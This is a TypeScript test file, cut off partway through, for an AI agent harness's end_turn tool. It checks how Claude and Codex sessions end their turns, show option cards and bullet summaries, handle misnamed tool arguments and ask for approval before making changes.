  const card = { asks: [{ question: 'When an email arrives for an open thread, how should its agent handle it?', options: [{ label: 'Start, careful mode', does: 'Ask before edits' }, { label: 'Wait for my tap', does: 'Leave the email until I tap' }, { label: 'Start, full access', does: 'Start work immediately' }] }] };
  toolCall(s, 'e1', END_TURN, card);
  const refused = await endTurn(card);
  assert.equal(refused.error, true);
  assert.ok(refused.text.startsWith(PLAIN_CARD_NUDGE), refused.text);
  assert.match(refused.text, /worked example/);
  s.out({ kind: 'event', event: { type: 'tool.result', itemId: 'e1', ok: false, text: refused.text, truncated: false, images: [] } });
  toolCall(s, 'e2', END_TURN, card);
  const taken = await endTurn(card);
  assert.equal(taken.error, false, taken.text);
});

// The sketch-first note (needs.ts, defersPicture): the same once-a-turn card
// note, in other words, for a card that offers the picture after the pick.
test('end_turn asks once for the picture before the pick, and that is the turn\'s one card note', async () => {
  const h = makeHarness();
  const { thread, s } = start(h);
  s.text('m1', 'Four ways the menu could work.');
  const t = buildThreadbearTools(h.runner, thread.id, Date.now, undefined, undefined, undefined, { oneReply: () => true, sleep: async () => undefined }).find((x) => x.name === 'end_turn')!;
  const endTurn = async (args: Record<string, unknown>) => {
    const r = (await t.handler(args as never, {})) as { content: { text: string }[]; isError?: boolean };
    return { text: r.content.map((c) => c.text).join('\n'), error: Boolean(r.isError) };
  };
  const card = { asks: [{ question: 'Hibernate menu: how should "or wake when my inbox empties" fit in, so I can mock it up?', options: [{ label: 'Tick box at bottom', does: 'Add a checkbox' }, { label: 'Hold Option key', does: 'Show it with Option held' }] }] };
  toolCall(s, 'e1', END_TURN, card);
  const refused = await endTurn(card);
  assert.equal(refused.error, true);
  assert.ok(refused.text.startsWith(PLAIN_CARD_NUDGE), refused.text);
  assert.match(refused.text, /Show first/);
  s.out({ kind: 'event', event: { type: 'tool.result', itemId: 'e1', ok: false, text: refused.text, truncated: false, images: [] } });
  // Called again as it was, it stands: no plain-card note on top.
  toolCall(s, 'e2', END_TURN, card);
  const taken = await endTurn(card);
  assert.equal(taken.error, false, taken.text);
});

test('end_turn asks once for done-card next rows to be read as the user will, in both forms', async () => {
  const forms = [
    {
      oneReply: true,
      withNext: { headline: 'Checked the card', needs: 'nothing', next: ['Draft a Slack message to David Winer to move Convex evals off my Ramp card'] },
      emptyNext: { headline: 'All done', needs: 'nothing', next: [] },
      blankNext: { headline: 'All done', needs: 'nothing', next: ['   '] },
      noNext: { headline: 'All done', needs: 'nothing' },
    },
    {
      oneReply: false,
      withNext: { summary: ['Checked the card.'], needs: 'nothing', next: ['Draft a Slack message to David Winer to move Convex evals off my Ramp card'] },
      emptyNext: { summary: ['All done.'], needs: 'nothing', next: [] },
      blankNext: { summary: ['All done.'], needs: 'nothing', next: ['   '] },
      noNext: { summary: ['All done.'], needs: 'nothing' },
    },
  ];
  const endTurnOf = (h: ReturnType<typeof makeHarness>, id: string, oneReply: boolean, plainCardNote?: boolean) => {
    const t = buildThreadbearTools(h.runner, id, Date.now, undefined, undefined, undefined, { oneReply: () => oneReply, plainCardNote, sleep: async () => undefined }).find((x) => x.name === 'end_turn')!;
    return async (args: Record<string, unknown>) => {
      const r = (await t.handler(args as never, {})) as { content: { text: string }[]; isError?: boolean };
      return { text: r.content.map((c) => c.text).join('\n'), error: Boolean(r.isError) };
    };
  };
  for (const { oneReply, withNext, emptyNext, blankNext, noNext } of forms) {
    const h = makeHarness();
    const { thread, s } = start(h);
    s.text('m1', 'Checked the billing setup.');
    const endTurn = endTurnOf(h, thread.id, oneReply);
    toolCall(s, 'e1', END_TURN, withNext);
    const refused = await endTurn(withNext);
    assert.equal(refused.error, true);
    assert.ok(refused.text.startsWith(PLAIN_CARD_NUDGE), refused.text);
    assert.match(refused.text, /follow-up rows/);
    s.out({ kind: 'event', event: { type: 'tool.result', itemId: 'e1', ok: false, text: refused.text, truncated: false, images: [] } });
    // Once a turn: called again as it was (or reworded), the done card stands.
    toolCall(s, 'e2', END_TURN, withNext);
    const taken = await endTurn(withNext);
    assert.equal(taken.error, false, taken.text);

    // Empty, whitespace-only, or omitted `next` rows never trigger the nudge.
    for (const plain of [emptyNext, blankNext, noNext]) {
      const other = makeHarness();
      const o = start(other);
      o.s.text('m1', 'Done.');
      toolCall(o.s, 'e1', END_TURN, plain);
      const fine = await endTurnOf(other, o.thread.id, oneReply)(plain);
      assert.equal(fine.error, false, fine.text);
    }

    // plainCardNote: false suppresses the next-row nudge too.
    const off = makeHarness();
    const f = start(off);
    f.s.text('m1', 'Done.');
    toolCall(f.s, 'e1', END_TURN, withNext);
    const quiet = await endTurnOf(off, f.thread.id, oneReply, false)(withNext);
    assert.equal(quiet.error, false, quiet.text);
  }
});

test('end_turn runs projectStepNote before plainCard on done-card next rows so switching to an option card still gets checked', async () => {
  const h = makeHarness();
  const { thread, s } = start(h);
  const proj = { id: 'p1', title: 'Quiet inbox', state: 'Next: tune the scoring rules', archived: false };
  const control = Object.assign(Object.create(h.runner), {
    get: (id: string) => ({ ...h.runner.get(id), projects: id === thread.id ? [{ id: proj.id, title: proj.title }] : [] }),
  });
  const projects = {
    list: () => [proj],
    get: () => ({ project: proj, threads: [], notes: [] }),
    // The record, which the note reads as this thread is told it (Brief ceilings).
    find: () => ({ ...proj, folders: [], goals: '', notes: '' }),
    create: () => proj,
    update: () => proj,
  } as unknown as Parameters<typeof buildThreadbearTools>[4];
  const t = buildThreadbearTools(control, thread.id, Date.now, undefined, projects, undefined, { oneReply: () => true, sleep: async () => undefined }).find((x) => x.name === 'end_turn')!;
  const callEnd = async (itemId: string, args: Record<string, unknown>) => {
    toolCall(s, itemId, END_TURN, args);
    const r = (await t.handler(args as never, {})) as { content: { text: string }[]; isError?: boolean };
    const out = { text: r.content.map((c) => c.text).join('\n'), error: Boolean(r.isError) };
    s.out({ kind: 'event', event: { type: 'tool.result', itemId, ok: !out.error, text: out.text, truncated: false, images: [] } });
    return out;
  };
  const doneWithNext = { headline: 'Done', needs: 'nothing', next: ['Tune Quiet inbox'] };
  const first = await callEnd('e1', doneWithNext);
  assert.equal(first.error, true);
  assert.match(first.text, /part of a project that isn't finished/, 'projectStepNote runs first');
  // Agent switches to an option card; plainCard is still available for the new option card.
  const optionCard = { headline: 'Tune Quiet inbox?', asks: [{ question: 'How should we tune Quiet inbox?', options: [{ label: 'Protect scorecards', does: 'Keep scorecards in the inbox' }, { label: 'Leave as is', does: 'Keep current rules' }] }] };
  const second = await callEnd('e2', optionCard);
  assert.equal(second.error, true);
  assert.ok(second.text.startsWith(PLAIN_CARD_NUDGE), second.text);
  assert.match(second.text, /each question and button/);
  const third = await callEnd('e3', optionCard);
  assert.equal(third.error, false, third.text);
});

test('end_turn refuses an ask written outside asks, naming where it goes (thread f0dd80e2, 19 Nov)', async () => {
  for (const oneReply of [true, false]) {
    const h = makeHarness();
    const { thread, s } = start(h);
    s.text('m1', 'Pushed the fix. Should I build secret_to next?');
    const t = buildThreadbearTools(h.runner, thread.id, Date.now, undefined, undefined, undefined, { oneReply: () => oneReply, sleep: async () => undefined, plainCardNote: false }).find((x) => x.name === 'end_turn')!;
    const call = async (args: Record<string, unknown>) => {
      const r = (await t.handler(args as never, {})) as { content: { text: string }[]; isError?: boolean };
      return { text: r.content.map((c) => c.text).join('\n'), error: Boolean(r.isError) };
    };
    // What the thread sent: the question and its answers on end_turn itself.
    const stray = { needs: 'you', ask: 'Build secret_to next?', options: '["File", "Keychain", "Not yet"]' };
    toolCall(s, 'e1', END_TURN, stray);
    const refused = await call(stray);
    assert.equal(refused.error, true, refused.text);
    assert.match(refused.text, /^Not ended: those arguments don't fit end_turn\./);
    assert.match(refused.text, /`ask`, `options` aren't end_turn's own fields/);
    assert.match(refused.text, /inside asks/);
    s.out({ kind: 'event', event: { type: 'tool.result', itemId: 'e1', ok: false, text: refused.text, truncated: false, images: [] } });
    // Written as asks, it's taken.
    const asks = oneReply
      ? { needs: 'you', asks: [{ question: 'Build secret_to next?', options: [{ label: 'Go', does: 'I go ahead now' }, { label: 'Not yet', does: 'I wait for your go-ahead' }] }] }
      : { needs: 'you', summary: ['Pushed the fix.'], asks: [{ action: 'Build secret_to next?', why: 'It keeps keys out of output.', options: [{ label: 'Go', does: 'I go ahead now' }, { label: 'Not yet', does: 'I wait for your go-ahead' }] }] };
    toolCall(s, 'e2', END_TURN, asks);
    const taken = await call(asks);
    assert.equal(taken.error, false, taken.text);
  }
});

test('bullet replies off: bullets alone are refused, and the summary gives way to the message', async () => {
  const h = makeHarness(undefined, { bulletReplies: false });
  const { thread, s } = start(h);
  const { call } = tools(h, thread.id, () => false);
  toolCall(s, 'b1', 'Bash', { command: 'npm test' });
  toolResult(s, 'b1');
  const args = { summary: ['Fixed the loader bug; tests pass.'], needs: 'nothing' };
  toolCall(s, 'e1', END_TURN, args);
  const refused = await call('end_turn', args);
  assert.equal(refused.error, true);
  assert.match(refused.text, /^Not ended/);
  s.out({ kind: 'event', event: { type: 'tool.result', itemId: 'e1', ok: false, text: refused.text, truncated: false, images: [] } });
  assert.ok(!h.events(thread.id).some((e) => e.type === 'assistant.text' && e.summary), 'no bullets from a refused call');

  s.text('m1:0', 'Fixed it.');
  toolCall(s, 'e2', END_TURN, args);
  const r = await call('end_turn', args);
  assert.equal(r.error, false);
  assert.doesNotMatch(r.text, /your bullets/);
  s.out({ kind: 'event', event: { type: 'tool.result', itemId: 'e2', ok: true, text: r.text, truncated: false, images: [] } });
  const summary = h.events(thread.id).find((e) => e.type === 'assistant.text' && e.summary);
  assert.ok(summary?.type === 'assistant.text' && summary.givesWay === true);
  assert.equal(h.runner.get(thread.id).preview, '- Fixed the loader bug; tests pass.', 'previews keep the bullets');
});

test('bullet replies off: a message that came only as narration is asked for again, and kept at any length', async () => {
  const h = makeHarness(undefined, { bulletReplies: false });
  const { thread, s } = start(h);
  const { call } = tools(h, thread.id, () => false);
  s.out({ kind: 'event', event: { type: 'assistant.text', itemId: 'm1:1', text: "I've explained the fix.", narration: true } });
  const args = { summary: ['Explained the fix in plenty of detail for you.'], needs: 'nothing' };
  toolCall(s, 'e1', END_TURN, args);
  const r = await call('end_turn', args);
  assert.equal(r.error, false, 'no refusal loop');
  assert.match(r.text, /Write the whole message again now/);
  s.out({ kind: 'event', event: { type: 'tool.result', itemId: 'e1', ok: true, text: r.text, truncated: false, images: [] } });
  s.text('m2:0', 'It was the loader.');
  s.text('m3:0', 'Over to you.');
  const texts = h.events(thread.id).filter((e) => e.type === 'assistant.text').map((e) => e.itemId);
  assert.deepEqual(texts, ['m1:1', 'e1.summary', 'm2:0']);
});

test('bullet replies off: Codex is asked for its whole final answer', async () => {
  const h = makeHarness(undefined, { bulletReplies: false });
  const { thread } = start(h);
  const list = buildThreadbearTools(h.runner, thread.id, Date.now, undefined, undefined, undefined, { plainCardNote: false, provider: 'codex', bulletReplies: () => false });
  const t = list.find((x) => x.name === 'end_turn')!;
  const r = (await t.handler({ summary: ['Fixed it.'] } as never, {})) as { content: { text: string }[] };
  assert.equal(r.content[0].text, 'Noted. Now write your final answer: it ends the turn.');
});

// Thread 2a0a9c2c, 30 Oct 2026: asked for the details for a call to Qantas,
// Opus called end_turn with "Put together the details you'll need" as a
// bullet and wrote the details after it, where the runner dropped them.
test('bullets with no message since the last step: end_turn says stop without asking for more, and a message after it is kept', async () => {
  const h = makeHarness();
  const { thread, s } = start(h);
  const { call } = tools(h, thread.id);
  toolCall(s, 'b1', 'Bash', { command: 'browserbear read 1' });
  toolResult(s, 'b1');
  const args = { summary: ["Put together the details you'll need for the Qantas call."], needs: 'you', asks: [{ action: 'Tell me what they said.', why: 'So I can update the trip page.' }] };
  toolCall(s, 'e1', END_TURN, args);
  const r = await call('end_turn', args);
  assert.equal(r.error, false);
  assert.match(r.text, /^Noted: this thread will wait in Needs you/);
  assert.match(r.text, /Stop here, with no more text: the user has your bullets/);
  // Asking whether the bullets stood for more had every agent write a
  // prose repeat of them (30 Oct 2026).
  assert.doesNotMatch(r.text, /write it now|haven't written/);
  assert.doesNotMatch(r.text, /second message/);
  s.out({ kind: 'event', event: { type: 'tool.result', itemId: 'e1', ok: true, text: r.text, truncated: false, images: [] } });
  // A line shorter than the bullets says no more than them: dropped.
  s.text('m1:0', 'Over to you.');
  // Thinking, as Opus did, then the details, streamed then whole.
  s.out({ kind: 'event', event: { type: 'reasoning', itemId: 'm2:0', text: 'The user has not got the details yet.' } });
  s.out({ kind: 'delta', delta: { type: 'assistant.text.delta', itemId: 'm2:1', text: '**Phone:**' } });
  s.text('m2:1', '**Phone:** 13 13 13\n\n**Bookings:** ABC123 (you), XYZ789 (Sam and Jo), last name EXAMPLE');
  // Anything after that is a repeat again.
  s.text('m3:0', 'Over to you. ' + 'x'.repeat(100));
  const texts = h.events(thread.id).filter((e) => e.type === 'assistant.text');
  assert.deepEqual(
    texts.map((e) => [e.itemId, e.text]),
    [
      ['e1.summary', "- Put together the details you'll need for the Qantas call."],
      ['m2:1', '**Phone:** 13 13 13\n\n**Bookings:** ABC123 (you), XYZ789 (Sam and Jo), last name EXAMPLE'],
    ],
  );
  assert.ok(!h.events(thread.id).some((e) => e.type === 'reasoning' && e.itemId === 'm2:0'), 'thinking after end_turn still goes');
  // The bullets stay the preview, as on the phone.
  assert.equal(h.runner.get(thread.id).preview, "- Put together the details you'll need for the Qantas call.");
});

test('bullets after a message: end_turn says stop, and text after it is dropped', async () => {
  const h = makeHarness();
  const { thread, s } = start(h);
  const { call } = tools(h, thread.id);
  toolCall(s, 'b1', 'Bash', { command: 'npm test' });
  toolResult(s, 'b1');
  s.text('m1:0', 'Tests pass. The bug was a missing await in the loader.');
  const args = { summary: ['Fixed the loader bug; tests pass.'], needs: 'nothing' };
  toolCall(s, 'e1', END_TURN, args);
  const r = await call('end_turn', args);
  assert.equal(r.error, false);
  assert.match(r.text, /Stop here, with no more text/);
  assert.match(r.text, /nothing written now reaches them/);
  assert.doesNotMatch(r.text, /the user has your bullets/);
  s.out({ kind: 'event', event: { type: 'tool.result', itemId: 'e1', ok: true, text: r.text, truncated: false, images: [] } });
  s.text('m2:0', 'Tests pass. The bug was a missing await in the loader.');
  const texts = h.events(thread.id).filter((e) => e.type === 'assistant.text');
  assert.deepEqual(texts.map((e) => e.itemId), ['m1:0', 'e1.summary']);
});

// Codex's final answer ends its turn, so its end_turn comes just before it.
// Told to call it after, Codex never did (28 Oct 2026).
test("Codex's end_turn comes before the final answer: never refused, and the answer after it is kept", async () => {
  const h = makeHarness();
  const { thread, s } = start(h);
  const t = buildThreadbearTools(h.runner, thread.id, Date.now, undefined, undefined, undefined, { plainCardNote: false, provider: 'codex' }).find((x) => x.name === 'end_turn')!;
  assert.match(t.description, /just before your final answer/);
  assert.doesNotMatch(t.description, /after your final message/);
  toolCall(s, 'b1', 'Bash', { command: 'gh pr view 384' });
  toolResult(s, 'b1');
  toolCall(s, 'e1', END_TURN, { needs: 'nothing' });
  const r = (await t.handler({ needs: 'nothing' } as never, {})) as { content: { text: string }[]; isError?: boolean };
  assert.equal(r.isError, undefined);
  assert.match(r.content[0].text, /Now write your final answer/);
  // Not the "ended" result, so the runner keeps the answer that follows.
  s.out({ kind: 'event', event: { type: 'tool.result', itemId: 'e1', ok: true, text: r.content[0].text, truncated: false, images: [] } });
  s.text('m1', 'Looks fine. Nothing needed from you.');
  assert.ok(h.events(thread.id).some((e) => e.type === 'assistant.text' && e.text === 'Looks fine. Nothing needed from you.'));
});

// Codex's half of the 6 Nov fix: end_turn asked in "Ask before edits".
test("A Codex thread in ask mode ends its turn and reads without asking, and asks before changing anything", async () => {
  const h = makeHarness();
  const { thread } = start(h);
  const list = buildThreadbearTools(h.runner, thread.id, Date.now, undefined, undefined, undefined, { plainCardNote: false, provider: 'codex', sleep: async () => {} });
  const asked: string[] = [];
  const codex = new CodexTools(list as ToolDefinition[], {
    requestApproval: async (r) => {
      asked.push(r.name.split('__').at(-1)!);
      return { decision: 'deny' };
    },
    cwd: () => '/tmp',
    mode: () => 'ask',
    rules: () => [],
    addRules: () => {},
  });
  const call = (tool: string, args: Record<string, unknown>) => codex.call({ threadId: 'n', turnId: 't', callId: tool, namespace: 'threadbear', tool, arguments: args }, { fromChild: false, signal: new AbortController().signal });
  const stale = await call('end_turn', { asks: [{ action: 'Deploy?', why: 'Tests passed', options: ['Yes', 'Wait'] }] });
  assert.equal(stale.success, false);
  assert.match(JSON.stringify(stale), /label, does/);
  assert.ok((await call('end_turn', { needs: 'nothing', summary: ['Checked it.'] })).success);
  assert.ok((await call('list_threads', {})).success);
  assert.deepEqual(asked, []);
  assert.equal((await call('send_message', { id: thread.id, text: 'hi' })).success, false);
  assert.deepEqual(asked, ['send_message']);
});

// A Codex thread's tool list is fixed when it starts, so what it was told
// end_turn takes can be from before One reply changed (1 Nov 2026, thread
// d8c829e8, refused for leaving out a question its schema never mentioned).
test("A Codex thread's end_turn is answered in the form the thread was given, whichever the setting is now", async () => {
  const h = makeHarness();
  const { thread } = start(h);
  const call = async (oneReply: boolean, args: Record<string, unknown>) => {
    const list = buildThreadbearTools(h.runner, thread.id, Date.now, undefined, undefined, undefined, { plainCardNote: false, tryFirstNote: false, provider: 'codex', oneReply: () => oneReply, sleep: async () => {} });
    const codex = new CodexTools(list as ToolDefinition[], { requestApproval: async () => ({ decision: 'allow' }), cwd: () => '/tmp', mode: () => 'full', rules: () => [], addRules: () => {} });
    const r = await codex.call({ threadId: 'n', turnId: 't', callId: 'c', namespace: 'threadbear', tool: 'end_turn', arguments: args }, { fromChild: false, signal: new AbortController().signal });
    return { ok: r.success, text: r.contentItems.map((c) => ('text' in c ? c.text : '')).join('') };
  };
  const bulletsAsk = { needs: 'you', summary: ['Reopened the tab.'], asks: [{ action: 'Complete Google verification in Chrome.', why: 'The dashboard is behind it.', reply: 'done', options: [{ label: 'Done', does: 'I continue from here' }] }] };
  const oneReplyAsk = { headline: 'Needs Google verification', needs: 'you', asks: [{ question: 'Complete Google verification in Chrome.', options: [{ label: 'Done', does: 'I carry on' }] }] };
  const bullet = /Now write your final answer/;
  const reply = /Now write your reply/;
  for (const setting of [true, false]) {
    let r = await call(setting, bulletsAsk);
    assert.ok(r.ok, r.text);
    assert.match(r.text, bullet, 'a thread with the old form hears the old form back');
    r = await call(setting, oneReplyAsk);
    assert.ok(r.ok, r.text);
    assert.match(r.text, reply, "a one-reply call's reply is what the runner keeps");
    // No asks and a summary: bullets, or its summary would be lost.
    r = await call(setting, { needs: 'nothing', summary: ['Checked it.'] });
    assert.match(r.text, bullet);
    r = await call(setting, { headline: 'Checked it', needs: 'nothing' });
    assert.match(r.text, reply);
    // Written after being refused by an older runner: both at once.
    r = await call(setting, { needs: 'you', summary: ['Reopened the tab.'], asks: [{ question: 'Complete Google verification.' }] });
    assert.ok(r.ok, r.text);
    assert.match(r.text, reply);
    // Nothing to tell them apart: the setting's form.
    r = await call(setting, { needs: 'nothing' });
    assert.match(r.text, setting ? reply : bullet);
    // Still checked against the form it's in.
    r = await call(setting, { asks: [{ action: 'No why.' }] });
    assert.equal(r.ok, false);
    assert.match(r.text, /asks\[0\]\.why/);
  }
  // A new thread is only shown the setting's form.
  const shown = (oneReply: boolean) => buildThreadbearTools(h.runner, thread.id, Date.now, undefined, undefined, undefined, { plainCardNote: false, provider: 'codex', oneReply: () => oneReply }).find((x) => x.name === 'end_turn')!.description;
  assert.notEqual(shown(true), shown(false));
});

// A resumed Claude session keeps the end_turn it first loaded, whatever the
// server lists now, so a call in the older form reaches a server on the newer
// one (1 Nov 2026, thread 1b770c6a: refused with a bare zod error). These go
// through the real MCP server, as its own validation is what refused it.
function mcpClient(h: ReturnType<typeof makeHarness>, selfId: string, oneReply: boolean) {
  const server = threadbearMcpServer(h.runner, selfId, undefined, undefined, undefined, () => true, () => oneReply);
  const waiting = new Map<number, (r: { result?: { tools?: { name: string; inputSchema: { properties: Record<string, unknown>; required?: string[] }; description: string }[]; content?: { text: string }[]; isError?: boolean } }) => void>();
  const transport = {
    onmessage: undefined as undefined | ((m: unknown) => void),
    start: async () => {},
    close: async () => {},
    send: async (m: { id: number; result: never }) => void waiting.get(m.id)?.(m),
  };
  let id = 0;
  const request = async (method: string, params: unknown) => {
    await (server.instance as unknown as { connected?: boolean; connect: (t: unknown) => Promise<void> }).connect(transport).catch(() => {});
    const n = ++id;
    return new Promise<Parameters<NonNullable<ReturnType<typeof waiting.get>>>[0]>((resolve) => {
      waiting.set(n, resolve);
      transport.onmessage!({ jsonrpc: '2.0', id: n, method, params });
    });
  };
  return {
    endTurnShown: async () => (await request('tools/list', {})).result!.tools!.find((t) => t.name === 'end_turn')!,
    call: async (name: string, args: Record<string, unknown>) => {
      const { result } = await request('tools/call', { name, arguments: args });
      return { text: result!.content!.map((c) => c.text).join('\n'), error: Boolean(result!.isError) };
    },
    endTurn: async (args: Record<string, unknown>) => {
      const { result } = await request('tools/call', { name: 'end_turn', arguments: args });
      return { text: result!.content!.map((c) => c.text).join('\n'), error: Boolean(result!.isError) };
    },
  };
}

// Until 22 Dec 2026 a name the schema didn't have was dropped without a word,
// so read_thread with `thread` showed the agent its own thread. Each through
// its real server, as that is where the name was lost.
test('a misnamed argument reads the thread it names, or is refused by name, on Claude, Codex and ACP', async () => {
  const h = makeHarness();
  const { thread: me } = start(h, 'My own thread');
  const { thread: other } = start(h, 'The other thread');
  const asked: string[] = [];
  const deps = {
    requestApproval: async (r: { name: string }) => {
      asked.push(r.name);
      return { decision: 'allow' as const };
    },
    cwd: () => '/tmp',
    mode: () => 'ask' as const,
    rules: () => [],
    addRules: () => {},
  };
  const list = () => buildThreadbearTools(h.runner, me.id, Date.now, undefined, undefined, undefined, { provider: 'codex', sleep: async () => {} }) as unknown as ToolDefinition[];
  const codex = new CodexTools(list(), deps);
  const acp = new AcpMcpServer(list(), { ...deps, log: nullLogger, label: 't' });
  const url = await acp.listen();
  type Call = (name: string, args: Record<string, unknown>) => Promise<{ text: string; error: boolean }>;
  const servers: Record<string, Call> = {
    claude: mcpClient(h, me.id, true).call,
    codex: async (tool, args) => {
      const r = await codex.call({ threadId: 'n', turnId: 't', callId: 'c', namespace: 'threadbear', tool, arguments: args }, { fromChild: false, signal: new AbortController().signal });
      return { text: r.contentItems.map((c) => ('text' in c ? c.text : '')).join(''), error: !r.success };
    },
    acp: async (name, args) => {
      const r = await fetch(url, { method: 'POST', headers: { 'content-type': 'application/json', authorization: `Bearer ${acp.token}` }, body: JSON.stringify({ jsonrpc: '2.0', id: 1, method: 'tools/call', params: { name, arguments: args } }) });
      const { result } = (await r.json()) as { result: { content: { text: string }[]; isError?: boolean } };
      return { text: result.content.map((c) => c.text).join(''), error: Boolean(result.isError) };
    },
  };
  try {
    for (const [on, call] of Object.entries(servers)) {
      for (const named of [{ threadId: other.id }, { id: other.id }, { thread: other.id }, { thread_id: other.id, limit: 5 }, { thread: other.id, threadId: other.id }]) {
        const r = await call('read_thread', named);
        assert.equal(r.error, false, `${on}: ${r.text}`);
        assert.match(r.text, new RegExp(`id: ${other.id}`), `${on} ${JSON.stringify(named)}`);
      }
      // Left out, null, or a client's own field: still this thread.
      for (const none of [{}, { thread: null }, { _meta: { progressToken: 1 } }]) assert.match((await call('read_thread', none)).text, new RegExp(`id: ${me.id}`), on);
      // Two threads named, or a name nothing explains: refused, never a guess.
      for (const [args, said] of [[{ thread: other.id, id: me.id }, /"thread" \(did you mean threadId\?\)/], [{ threadName: 'x' }, /no argument called "threadName"\. It takes threadId, id, messages/]] as const) {
        const r = await call('read_thread', args);
        assert.equal(r.error, true, on);
        assert.match(r.text, said, on);
      }
      // One that changes something says which name it wants and does nothing.
      const renamed = await call('update_thread', { thread: other.id, title: 'Renamed' });
      assert.equal(renamed.error, true, on);
      assert.match(renamed.text, /^Nothing was done: update_thread has no argument called "thread" \(did you mean threadId\?\)/, on);
      const sent = await call('send_message', { threadId: other.id, message: 'Hi' });
      assert.match(sent.text, /"message" \(did you mean text\?\)/, on);
      // What's missing or wrong is still said.
      const bad = await call('read_thread', { messages: 500 });
      assert.equal(bad.error, true, on);
      assert.match(bad.text, /don't fit read_thread[\s\S]*messages/, on);
    }
  } finally {
    acp.close();
  }
  // What Claude's adapter asks before it puts up a card (adapter.test.ts).
  const server = threadbearMcpServer(h.runner, me.id);
  assert.match(findServerArgProblem(server, 'update_thread', { thread: other.id }) ?? '', /did you mean threadId/);
  assert.equal(findServerArgProblem(server, 'update_thread', { threadId: other.id }), undefined);
  assert.deepEqual(asked, [], 'a call that will be refused never puts up a card');
  assert.notEqual(h.runner.get(me.id).title, 'Renamed');
  assert.equal(toolTitle('mcp__threadbear__read_thread', { thread: other.id }, '/tmp'), `Read thread ${other.id.slice(0, 8)}`);
});

test('update_project: a misnamed note is refused, and a coordinator from an old session is still taken', () => {
  const takes = ['project', 'appendNote', 'notes'];
  assert.match((settleToolArgs('update_project', takes, { project: 'p', appendNotes: 'x' }) as { problem: string }).problem, /"appendNotes" \(did you mean appendNote\?\)/);
  assert.deepEqual(settleToolArgs('update_project', takes, { project: 'p', coordinator: {} }), { args: { project: 'p', coordinator: {} } });
  assert.deepEqual(settleToolArgs('read_project', ['project'], { projectId: 'p' }), { args: { project: 'p' } });
});

// The plain-card note (needs.ts) comes once a turn to a card with answers to
// pick from; these tests are about other things, so they answer it first, as
// an agent does, by calling end_turn again.
async function pastPlainCardNote(s: ReturnType<typeof start>['s'], endTurn: (a: Record<string, unknown>) => Promise<{ text: string; error: boolean }>, input: Record<string, unknown>) {
  toolCall(s, 'e0', END_TURN, input);
  const r = await endTurn(input);
  assert.ok(r.text.startsWith(PLAIN_CARD_NUDGE), r.text);
  s.out({ kind: 'event', event: { type: 'tool.result', itemId: 'e0', ok: false, text: r.text, truncated: false, images: [] } });
}

const OLD_ASK = { summary: ['Worked out the story.'], needs: 'you', asks: [{ action: 'Which story should be the spine?', why: "Once you pick, I'll build it.", options: [{ label: 'No state', does: 'I build the stateless example' }, { label: 'One database', does: 'I build the database example' }], suggested: 0 }] };

test('A Claude session on the older end_turn, with its message written, is taken as it is, under one reply', async () => {
  const h = makeHarness();
  const { thread, s } = start(h);
  const mcp = mcpClient(h, thread.id, true);
  s.text('m1', 'Here is the whole story, as the old description said to write it first.');
  await pastPlainCardNote(s, mcp.endTurn, OLD_ASK);
  toolCall(s, 'e1', END_TURN, OLD_ASK);
  const r = await mcp.endTurn(OLD_ASK);
  assert.equal(r.error, false, r.text);
  assert.match(r.text, /Stop here/);
  assert.match(r.text, /your message above is the reply/);
  assert.doesNotMatch(r.text, /Now write your reply/);
  s.out({ kind: 'event', event: { type: 'tool.result', itemId: 'e1', ok: true, text: r.text, truncated: false, images: [] } });
  // Its message is the reply: the bullets don't come in over it.
  assert.ok(!h.events(thread.id).some((e) => e.type === 'assistant.text' && e.summary));
  s.result('completed');
  await tick();
  const card = h.runner.get(thread.id);
  assert.equal(card.needs, 'you');
  assert.equal(card.asks?.[0]?.action, 'Which story should be the spine?');
  assert.deepEqual(card.asks?.[0]?.options, ['No state', 'One database']);
  assert.equal(card.asks?.[0]?.suggested, 0);
});

test('A Claude session on the older end_turn with no message yet is asked for it, and that is the reply', async () => {
  const h = makeHarness();
  const { thread, s } = start(h);
  const mcp = mcpClient(h, thread.id, true);
  toolCall(s, 'b1', 'Bash', { command: 'npm test' });
  toolResult(s, 'b1');
  await pastPlainCardNote(s, mcp.endTurn, OLD_ASK);
  toolCall(s, 'e1', END_TURN, OLD_ASK);
  const r = await mcp.endTurn(OLD_ASK);
  assert.equal(r.error, false, r.text);
  assert.match(r.text, /Now write your reply/);
  s.out({ kind: 'event', event: { type: 'tool.result', itemId: 'e1', ok: true, text: r.text, truncated: false, images: [] } });
  s.text('m1', 'The tests pass.');
  const reply = h.events(thread.id).find((e) => e.type === 'assistant.text' && e.itemId === 'm1');
  assert.ok(reply && reply.type === 'assistant.text' && reply.final);
  assert.ok(!h.events(thread.id).some((e) => e.type === 'assistant.text' && e.summary));
});

// The other way round: One reply turned off. This CLI ends the turn at an
// accepted end_turn (adapter.ts, terminalMcpTools), so "write your reply next"
// would never be read: it's the bullets handler that has to answer.
test('A Claude session on the one-reply end_turn, with One reply off, writes its reply first', async () => {
  const h = makeHarness();
  const { thread, s } = start(h);
  const mcp = mcpClient(h, thread.id, false);
  const input = { headline: 'Needs a pick', asks: [{ question: 'Which story?', options: [{ label: 'No state', does: 'I prototype it' }] }] };
  toolCall(s, 'b1', 'Bash', { command: 'npm test' });
  toolResult(s, 'b1');
  toolCall(s, 'e1', END_TURN, input);
  const refused = await mcp.endTurn(input);
  assert.equal(refused.error, true);
  assert.match(refused.text, /Please write the whole answer as ordinary text/);
  s.text('m1', 'Three stories, here they are.');
  await pastPlainCardNote(s, mcp.endTurn, input);
  toolCall(s, 'e2', END_TURN, input);
  const r = await mcp.endTurn(input);
  assert.equal(r.error, false, r.text);
  assert.match(r.text, /^Noted: this thread will wait in Needs you/);
  assert.doesNotMatch(r.text, /Now write your reply/);
});

test('end_turn checks each approval even after a retry with a link and answers on a different ask', async () => {
  const choices = [{ label: 'Merge', does: 'Merge the change' }, { label: 'Wait', does: 'Keep the PR open' }];
  const links = [{ title: 'Open PR #407', url: 'https://github.com/example/repo/pull/407' }];
  for (const oneReply of [true, false]) {
    const h = makeHarness();
    const { thread } = start(h);
    const { call } = tools(h, thread.id, () => true, () => oneReply);
    const ask = (question: string) => oneReply ? { question } : { action: question, why: 'The checks passed.' };
    if (!oneReply) {
      // A refusal asking for the reply first would retain the incomplete card.
      const early = await call('end_turn', { asks: [ask('Merge PR #407?')] });
      assert.match(early.text, /asks\[0\]\.options/);
    }
    const first = { ...ask('Spend $18.50 on the run?'), options: [{ label: 'Run', does: 'Run now' }, { label: 'Wait', does: 'Wait for the schedule' }] };
